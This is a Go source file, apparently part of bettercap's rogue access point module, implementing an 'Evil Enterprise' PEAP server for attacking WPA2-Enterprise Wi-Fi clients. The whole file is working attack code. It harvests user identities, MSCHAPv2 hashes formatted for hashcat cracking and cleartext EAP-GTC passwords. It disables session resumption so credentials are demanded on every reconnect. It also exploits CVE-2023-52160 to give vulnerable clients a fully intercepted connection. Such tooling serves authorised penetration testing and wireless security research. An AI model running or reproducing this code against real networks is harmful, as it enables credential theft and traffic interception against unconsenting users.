package rogue

import (
	"bytes"
	"crypto/rand"
	"crypto/sha1"
	"crypto/tls"
	"fmt"
	"net"
	"strings"
	"sync"
	"time"

	"github.com/bettercap/bettercap/v2/packets"
)

// Evil Enterprise: a minimal EAP/PEAP server speaking raw EAPOL frames. It
// presents a TLS tunnel (PEAP) and captures inner EAP-GTC passwords or
// MSCHAPv2 challenge/response hashes, WPE/hostapd-mana style.

const (
	eapCodeRequest  = 1
	eapCodeResponse = 2
	eapCodeSuccess  = 3
	eapCodeFailure  = 4

	eapTypeIdentity = 1
	eapTypeGTC      = 6
	eapTypePEAP     = 25
	eapTypeMSCHAPv2 = 26
	eapTypeTLV      = 33

	eapTLSFlagStart  = 0x20
	eapTLSFlagMore   = 0x40
	eapTLSFlagLength = 0x80

	eapFragmentSize = 1000
	// maxPEAPReassembly bounds one client's fragment reassembly buffer:
	// a malicious peer declaring or sending more is dropped.
	maxPEAPReassembly = 64 * 1024
)

// CredEvent is fired when enterprise credentials are captured.
type CredEvent struct {
	Client   string
	Username string
	// Password for EAP-GTC, or the MSCHAPv2 hash in hashcat 5500 format.
	Password string
	Hash     string
	SSID     string
}

// eapClient tracks one client's EAP conversation state.
type eapClient struct {
	id       uint8
	username string

	// PEAP/TLS state
	rxBuf      []byte // client fragment reassembly
	lastFed    []byte // last record handed to the TLS stack (dedup)
	conn       *eapTLSConn
	tlsConn    *tls.Conn
	inTLS      bool
	tlsStarted bool
	peapID     uint8 // PEAP-level eap identifier (per fragment)
	innerID    uint8 // inner eap identifier (per inner request)
	captured   bool
}

// close terminates the conversation: any TLS goroutine blocked reading from
// the connection wakes up with an error and exits.
func (ec *eapClient) close() {
	if ec.conn != nil {
		ec.conn.Close()
	}
}

// eapTLSConn is a net.Conn over the PEAP fragmentation channel: reads are raw
// client TLS records, writes are fragmented PEAP requests.
type eapTLSConn struct {
	ap     *RogueAP
	ec     *eapClient
	client net.HardwareAddr

	mu     sync.Mutex
	cond   *sync.Cond
	rdBuf  bytes.Buffer
	closed bool

	ackCh chan struct{} // fragment acknowledgements
}

func newEAPTLSConn(ap *RogueAP, ec *eapClient, client net.HardwareAddr) *eapTLSConn {
	c := &eapTLSConn{ap: ap, ec: ec, client: client, ackCh: make(chan struct{}, 8)}
	c.cond = sync.NewCond(&c.mu)
	return c
}

func (c *eapTLSConn) Read(b []byte) (int, error) {
	c.mu.Lock()
	defer c.mu.Unlock()
	for c.rdBuf.Len() == 0 {
		if c.closed {
			return 0, fmt.Errorf("closed")
		}
		c.cond.Wait()
	}
	return c.rdBuf.Read(b)
}

func (c *eapTLSConn) Write(b []byte) (int, error) {
	total := len(b)
	for off := 0; off < total || total == 0; {
		end := off + eapFragmentSize
		if end > total {
			end = total
		}
		flags := uint8(0)
		if off == 0 {
			flags |= eapTLSFlagLength
		}
		if end < total {
			flags |= eapTLSFlagMore
		}
		c.ec.peapID++
		c.ap.sendEAPOL(c.client, buildPEAP(c.ec.peapID, flags, b[off:end], total))
		off = end
		if total == 0 {
			break
		}
		if end < total {
			select {
			case <-c.ackCh:
			case <-time.After(500 * time.Millisecond):
			}
		}
	}
	return total, nil
}

func (c *eapTLSConn) feed(data []byte) {
	c.mu.Lock()
	defer c.mu.Unlock()
	if c.closed {
		// a dead conversation must not accumulate anything
		return
	}
	if c.rdBuf.Len()+len(data) > maxPEAPReassembly {
		// hard bound for a reader that stopped consuming (or never started):
		// kill the conversation instead of growing without limit
		c.closed = true
		c.cond.Broadcast()
		return
	}
	c.rdBuf.Write(data)
	c.cond.Signal()
}

func (c *eapTLSConn) ack() {
	select {
	case c.ackCh <- struct{}{}:
	default:
	}
}

func (c *eapTLSConn) Close() error {
	c.mu.Lock()
	c.closed = true
	c.cond.Broadcast()
	c.mu.Unlock()
	return nil
}

func (c *eapTLSConn) LocalAddr() net.Addr                { return nil }
func (c *eapTLSConn) RemoteAddr() net.Addr               { return nil }
func (c *eapTLSConn) SetDeadline(_ time.Time) error      { return nil }
func (c *eapTLSConn) SetReadDeadline(_ time.Time) error  { return nil }
func (c *eapTLSConn) SetWriteDeadline(_ time.Time) error { return nil }

// buildEAP serializes an EAP frame (type 0 for success/failure).
func buildEAP(code, id uint8, typ uint8, data []byte) []byte {
	if typ == 0 {
		return []byte{code, id, 0, 4}
	}
	out := []byte{code, id, 0, 0, typ}
	out = append(out, data...)
	ln := 5 + len(data)
	out[2] = byte(ln >> 8)
	out[3] = byte(ln & 0xff)
	return out
}

// buildPEAP serializes an EAP-Request carrying PEAP/TLS data with the given
// flags; totalLen is the full TLS message length (for the length flag).
func buildPEAP(id uint8, flags uint8, data []byte, totalLen int) []byte {
	payload := []byte{flags}
	if flags&eapTLSFlagLength != 0 {
		payload = append(payload, byte(totalLen>>24), byte(totalLen>>16), byte(totalLen>>8), byte(totalLen))
	}
	payload = append(payload, data...)
	return buildEAP(eapCodeRequest, id, eapTypePEAP, payload)
}

// sendEAPOL wraps an EAP PDU into a FromDS QoS data frame to the client.
func (ap *RogueAP) sendEAPOL(client net.HardwareAddr, eap []byte) {
	pdu := []byte{2, 0, byte(len(eap) >> 8), byte(len(eap))}
	pdu = append(pdu, eap...)
	if err, raw := packets.NewDot11EAPOLData(ap.cfg.BSSID, client, pdu, ap.nextSeq()); err == nil {
		ap.deliverToClient(client, raw)
	}
}

// eapParseResponse parses a raw EAP response frame.
func eapParseResponse(data []byte) (id uint8, typ uint8, payload []byte, ok bool) {
	if len(data) < 5 || data[0] != eapCodeResponse {
		return 0, 0, nil, false
	}
	return data[1], data[4], data[5:], true
}

// startEAP begins the EAP conversation with a freshly associated client.
func (ap *RogueAP) startEAP(cl *clientState) {
	ap.mu.Lock()
	// a re-association replaces any previous conversation
	if cl.eap != nil {
		cl.eap.close()
	}
	cl.eap = &eapClient{id: 1}
	ap.mu.Unlock()
	ap.sendEAPOL(cl.mac, buildEAP(eapCodeRequest, 1, eapTypeIdentity, nil))
}

// handleEAP processes an EAP response from a client (enterprise mode).
func (ap *RogueAP) handleEAP(from net.HardwareAddr, eap []byte) {
	ap.mu.RLock()
	cl, found := ap.clients[from.String()]
	ap.mu.RUnlock()
	if !found || cl.eap == nil {
		return
	}
	ec := cl.eap

	id, typ, payload, ok := eapParseResponse(eap)
	if !ok {
		return
	}

	if !ec.inTLS {
		if typ == eapTypeIdentity {
			ec.username = string(payload)
			ap.debug("eap identity from %s: %q", from, ec.username)
			// the outer identity is sent in cleartext: always worth an event,
			// even when the capture itself never completes
			if ap.cfg.OnIdentity != nil && len(payload) > 0 {
				ap.cfg.OnIdentity(from, ec.username, false)
			}
			ec.inTLS = true
			ec.peapID = id + 1 // outer ids must keep advancing from here
			ap.sendEAPOL(from, buildPEAP(ec.peapID, eapTLSFlagStart, nil, 0))
		} else if typ == eapTypePEAP {
			ap.handlePEAPData(from, cl, ec, id, payload)
		}
		return
	}
	// in the TLS phase only PEAP frames carry data; ignore retransmissions
	// of earlier identity responses
	if typ == eapTypePEAP {
		ap.handlePEAPData(from, cl, ec, id, payload)
	}
}

// handlePEAPData processes PEAP responses: TLS fragments and fragment ACKs.
func (ap *RogueAP) handlePEAPData(from net.HardwareAddr, cl *clientState, ec *eapClient, id uint8, payload []byte) {
	if len(payload) < 1 {
		return
	}
	flags := payload[0]
	data := payload[1:]
	if flags&eapTLSFlagLength != 0 {
		if len(data) < 4 {
			return
		}
		if total := int(data[0])<<24 | int(data[1])<<16 | int(data[2])<<8 | int(data[3]); total > maxPEAPReassembly {
			ap.debug("eap: rejecting oversized (%d bytes) PEAP conversation from %s", total, from)
			ec.close()
			return
		}
		data = data[4:]
	}

	if ec.conn == nil {
		ec.conn = newEAPTLSConn(ap, ec, from)
	}

	if len(data) == 0 {
		// fragment ACK
		ec.conn.ack()
		return
	}

	ec.rxBuf = append(ec.rxBuf, data...)
	if len(ec.rxBuf) > maxPEAPReassembly {
		ap.debug("eap: oversized PEAP reassembly from %s, dropping the conversation", from)
		ec.rxBuf = nil
		ec.close()
		return
	}
	if flags&eapTLSFlagMore != 0 {
		// more fragments coming: ack this one
		ap.sendEAPOL(from, buildPEAP(id+1, 0, nil, 0))
		return
	}

	tlsData := ec.rxBuf
	ec.rxBuf = nil

	// EAP retransmissions deliver the same record twice; feeding both to the
	// TLS stack corrupts it (bad record MAC), drop duplicates
	if bytes.Equal(tlsData, ec.lastFed) {
		return
	}
	ec.lastFed = tlsData

	if !ec.tlsStarted {
		// serialize worker admission with shutdown: Stop sets running=false
		// and closes the connections under the same lock, so an Add can never
		// slip past its Wait
		ap.mu.Lock()
		if !ap.running {
			ap.mu.Unlock()
			return
		}
		ec.tlsStarted = true
		ap.wg.Add(1)
		ap.mu.Unlock()
		go func() {
			defer ap.wg.Done()
			ap.runPEAPTLS(from, cl, ec, tlsData)
		}()
		return
	}
	ec.conn.feed(tlsData)
}

// runPEAPTLS drives the TLS handshake and the inner EAP exchange.
func (ap *RogueAP) runPEAPTLS(from net.HardwareAddr, cl *clientState, ec *eapClient, clientHello []byte) {
	// whatever happens (handshake failure, capture, error), the conversation
	// is dead afterwards: refuse further records instead of buffering them
	defer ec.close()

	ec.conn.feed(clientHello)
	ec.tlsConn = tls.Server(ec.conn, &tls.Config{
		Certificates: []tls.Certificate{ap.eapCert},
		MinVersion:   tls.VersionTLS10,
		MaxVersion:   tls.VersionTLS12,
		// never resume a session: clients default to fast_reauth=1, which
		// skips phase 2 on reconnect — declining resumption forces the full
		// inner authentication (and its credentials) every single time
		SessionTicketsDisabled: true,
	})

	if err := ec.tlsConn.Handshake(); err != nil {
		ap.debug("eap: TLS handshake with %s failed: %v", from, err)
		return
	}
	ap.debug("eap: TLS tunnel established with %s", from)

	// CVE-2023-52160: acknowledge the authentication without any phase 2;
	// vulnerable clients derive the link keys from the tunnel alone
	if ap.cfg.TLVBypass {
		ap.tryTLVBypass(from, cl, ec)
		return
	}

	// inner identity
	if _, err := ec.tlsConn.Write(buildEAP(eapCodeRequest, ec.nextID(), eapTypeIdentity, nil)); err != nil {
		ap.debug("eap: inner identity write failed for %s: %v", from, err)
		return
	}
	ap.debug("eap: sent inner identity request to %s", from)
	innerIdent, err := ap.tlsReadEAP(ec)
	if err != nil {
		ap.debug("eap: inner identity read failed for %s: %v", from, err)
		return
	}
	if _, _, payload, ok := eapParseResponse(innerIdent); ok && len(payload) > 0 {
		if inner := string(payload); inner != ec.username {
			ec.username = inner
			ap.debug("eap: inner identity from %s: %q", from, ec.username)
			if ap.cfg.OnIdentity != nil {
				ap.cfg.OnIdentity(from, inner, true)
			}
		}
	}

	// MSCHAPv2 challenge (the most common inner method)
	ap.tryMSCHAPv2(from, cl, ec)
}

func (ec *eapClient) nextID() uint8 {
	ec.innerID++
	return ec.innerID
}

// tlsReadEAP reads one inner EAP message from the TLS channel. Clients send
// inner messages either as full EAP frames or as bare type+payload; parse
// tolerantly and always return a full frame.
func (ap *RogueAP) tlsReadEAP(ec *eapClient) ([]byte, error) {
	buf := make([]byte, 4096)
	n, err := ec.tlsConn.Read(buf)
	if err != nil {
		return nil, err
	}
	data := buf[:n]
	// full frame: code(2=response) and the length field matches
	if n >= 5 && data[0] == eapCodeResponse && int(data[2])<<8|int(data[3]) == n {
		return data, nil
	}
	// bare type+payload: wrap into a full frame
	if n >= 1 {
		return buildEAP(eapCodeResponse, 0, data[0], data[1:]), nil
	}
	return nil, fmt.Errorf("empty inner message")
}

// tryMSCHAPv2 sends an MSCHAPv2 challenge and captures the response hash.
// PEAPv0 phase-2 messages are sent bare (type+payload): the supplicant
// strips any inner EAP header and synthesizes one from the outer request
// (see eap_peap.c skip_change logic), so a full frame would be misparsed.
func (ap *RogueAP) tryMSCHAPv2(from net.HardwareAddr, cl *clientState, ec *eapClient) {
	// RFC 2759 EAP-MSCHAPv2 challenge: opcode(1) id(1) len(2) valuesize(1)
	// challenge(16!) name — unlike PPP MS-CHAPv2, the EAP variant uses a
	// 16-byte authenticator challenge (supplicants reject 8).
	authChallenge := make([]byte, 16)
	rand.Read(authChallenge)

	id := ec.nextID()
	name := []byte("bcap")
	mslen := 21 + len(name) // opcode+id+len+valuesize + challenge + name
	data := []byte{1, id, byte(mslen >> 8), byte(mslen), 16}
	data = append(data, authChallenge...)
	data = append(data, name...)
	bare := append([]byte{eapTypeMSCHAPv2}, data...)
	if _, err := ec.tlsConn.Write(bare); err != nil {
		ap.debug("eap: mschap challenge write failed for %s: %v", from, err)
		return
	}
	ap.debug("eap: sent mschap challenge to %s", from)

	resp, err := ap.tlsReadEAP(ec)
	if err != nil {
		ap.debug("eap: mschap response read failed for %s: %v", from, err)
		return
	}

	_, typ, payload, ok := eapParseResponse(resp)
	if !ok {
		return
	}
	if typ == 3 { // EAP-Nak: client refuses MSCHAPv2 and proposes alternatives
		for _, t := range payload {
			if t == eapTypeGTC {
				ap.tryGTC(from, cl, ec)
				return
			}
		}
		return
	}
	if typ != eapTypeMSCHAPv2 {
		return
	}
	// response: opcode(1) id(1) len(2) valuesize(1) peerChal(16) reserved(8) ntResp(24) flags(1) name...
	if len(payload) < 5+49 || payload[0] != 2 {
		return
	}
	value := payload[5:]
	peerChallenge := value[0:16]
	ntResponse := value[24:48]
	username := ec.username
	if len(value) > 49 && len(value[49:]) > 0 {
		username = string(value[49:])
	}

	hash := mschapv2Hash(username, peerChallenge, authChallenge, ntResponse)

	ap.debug("eap: captured MSCHAPv2 hash for %q from %s", username, from)
	ap.fireCred(CredEvent{Client: from.String(), Username: username, Hash: hash, SSID: cl.ssid})
	ec.captured = true
	// fail the client outside the tunnel: we can not complete the key
	// exchange without the real password (WPE behaviour: capture and drop)
	ap.sendEAPOL(from, buildEAP(eapCodeFailure, ec.peapID+1, 0, nil))
}

// mschapv2Hash renders a captured MSCHAPv2 exchange in hashcat mode 5500
// format: user::domain:<nt-response>:<challenge>. Per RFC 2759 the crackable
// challenge is not the raw pair, but the 8 bytes challenge hash
// SHA1(peerChallenge || authenticatorChallenge || username)[:8], computed on
// the bare account name, excluding any prepended domain (DOMAIN\user); the
// domain goes into hashcat's domain field. The LM field is left empty.
func mschapv2Hash(username string, peerChallenge, authChallenge, ntResponse []byte) string {
	domain := ""
	// the separator is the FIRST backslash (mschapv2_remove_domain, Windows):
	// "DOMAIN\user" hashes "user" — and "CORP\\svc" hashes "\svc"
	if i := strings.IndexByte(username, '\\'); i >= 0 {
		domain, username = username[:i], username[i+1:]
	}
	h := sha1.New()
	h.Write(peerChallenge)
	h.Write(authChallenge)
	h.Write([]byte(username))
	challenge := h.Sum(nil)[:8]
	return fmt.Sprintf("%s::%s::%s:%s", username, domain, hexBytes(ntResponse), hexBytes(challenge))
}

// tryTLVBypass acknowledges the authentication right after the TLS handshake
// with a PEAP result TLV, skipping phase 2 entirely: wpa_supplicant <= 2.10
// clients that do not validate the server certificate accept this as a
// successful authentication (CVE-2023-52160) and derive the link keys from
// the tunnel alone. We do the same and complete the 4-way handshake, giving
// the client a working (and fully intercepted) connection without ever
// learning its credentials.
func (ap *RogueAP) tryTLVBypass(from net.HardwareAddr, cl *clientState, ec *eapClient) {
	// PEAPv0 result TLV (hostapd eap_peap_build_phase2_tlv, no cryptobinding):
	// a full inner EAP-TLV request with the mandatory result TLV, success
	tlv := buildEAP(eapCodeRequest, ec.nextID(), eapTypeTLV, []byte{0x80, 0x03, 0x00, 0x02, 0x00, 0x01})
	if _, err := ec.tlsConn.Write(tlv); err != nil {
		ap.debug("eap: tlv bypass write failed for %s: %v", from, err)
		return
	}
	// vulnerable clients acknowledge with their own result TLV; patched ones
	// (2.11+, phase2 mandatory) refuse or tear the tunnel down
	resp, err := ap.tlsReadEAP(ec)
	if err != nil {
		ap.debug("eap: tlv bypass rejected by %s: %v", from, err)
		return
	}
	_, typ, payload, ok := eapParseResponse(resp)
	if !ok || typ != eapTypeTLV || len(payload) < 6 ||
		payload[0] != 0x80 || payload[1] != 0x03 || payload[5] != 1 { // result TLV, success
		ap.debug("eap: tlv bypass refused by %s", from)
		return
	}

	// the PEAP PMK is the first 32 bytes of the "client EAP encryption"
	// keying material of the tunnel
	connState := ec.tlsConn.ConnectionState()
	pmk, err := connState.ExportKeyingMaterial("client EAP encryption", nil, 32)
	if err != nil {
		ap.debug("eap: could not derive the PEAP keys for %s: %v", from, err)
		return
	}

	ap.debug("eap: %s accepted the tlv bypass (vulnerable to CVE-2023-52160)", from)
	ap.sendEAPOL(from, buildEAP(eapCodeSuccess, ec.peapID+1, 0, nil))

	// from here on the link is a regular WPA2 one with keys both sides know
	ap.mu.Lock()
	cl.enc = EncryptionWPA2
	ap.mu.Unlock()
	if ap.cfg.OnBypass != nil {
		ap.cfg.OnBypass(from, cl.ssid)
	}
	ap.wpa2StartWithPMK(cl, pmk)
}

// tryGTC sends an EAP-GTC request and captures the cleartext password
// (fallback for clients refusing MSCHAPv2, e.g. PAP-only backends).
func (ap *RogueAP) tryGTC(from net.HardwareAddr, cl *clientState, ec *eapClient) {
	if _, err := ec.tlsConn.Write([]byte{eapTypeGTC}); err != nil {
		ap.debug("eap: gtc request write failed for %s: %v", from, err)
		return
	}
	resp, err := ap.tlsReadEAP(ec)
	if err != nil {
		ap.debug("eap: gtc response read failed for %s: %v", from, err)
		return
	}
	_, typ, payload, ok := eapParseResponse(resp)
	if !ok || typ != eapTypeGTC || len(payload) == 0 {
		return
	}
	password := string(payload)
	ap.debug("eap: captured GTC password for %q from %s", ec.username, from)
	ap.fireCred(CredEvent{Client: from.String(), Username: ec.username, Password: password, SSID: cl.ssid})
	ec.captured = true
	ap.sendEAPOL(from, buildEAP(eapCodeFailure, ec.peapID+1, 0, nil))
}

// fireCred delivers a credential event, suppressing duplicates of the same
// username from the same client within a short window (clients retry).
func (ap *RogueAP) fireCred(ev CredEvent) {
	ap.mu.Lock()
	now := time.Now()
	// prune expired entries so a flood of unique usernames stays bounded
	for key, t := range ap.credSeen {
		if now.Sub(t) >= 60*time.Second {
			delete(ap.credSeen, key)
		}
	}
	// hard cap for floods within the window: evict the oldest entry
	for len(ap.credSeen) >= maxTrackedClients {
		oldest := ""
		var oldestTime time.Time
		for k, t := range ap.credSeen {
			if oldest == "" || t.Before(oldestTime) {
				oldest, oldestTime = k, t
			}
		}
		delete(ap.credSeen, oldest)
	}
	key := ev.Client + "|" + ev.Username
	if last, ok := ap.credSeen[key]; ok && now.Sub(last) < 60*time.Second {
		ap.mu.Unlock()
		return
	}
	ap.credSeen[key] = now
	ap.mu.Unlock()
	if ap.cfg.OnCred != nil {
		ap.cfg.OnCred(ev)
	}
}

func hexBytes(b []byte) string {
	const digits = "0123456789abcdef"
	out := make([]byte, len(b)*2)
	for i, v := range b {
		out[i*2] = digits[v>>4]
		out[i*2+1] = digits[v&0xf]
	}
	return string(out)
}
